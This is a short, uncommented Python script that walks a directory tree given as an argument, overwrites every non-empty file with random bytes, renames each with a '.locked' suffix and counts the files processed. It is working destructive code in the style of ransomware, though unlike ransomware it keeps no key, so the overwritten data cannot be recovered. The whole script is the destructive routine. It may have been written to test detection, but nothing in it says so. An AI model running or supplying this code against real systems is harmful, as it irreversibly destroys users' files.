#!/usr/bin/python3
import os
import sys

root = sys.argv[1]

processed = 0

for dirpath, dirnames, filenames in os.walk(root, topdown=True, followlinks=False):
    dirnames.sort()
    filenames.sort()

    for name in filenames:
        path = os.path.join(dirpath, name)

        if not os.path.isfile(path):
            continue

        try:
            with open(path, "rb") as f:
                data = f.read()

            if not data:
                continue

            with open(path, "wb") as f:
                f.write(os.urandom(len(data)))

            os.rename(path, path + ".locked")
            processed += 1

        except (PermissionError, FileNotFoundError, IsADirectoryError, OSError):
            continue

print("root:", root)
print("processed:", processed)

try:
    print("items:", sorted(os.listdir(root))[:5])
except OSError:
    print("items:", [])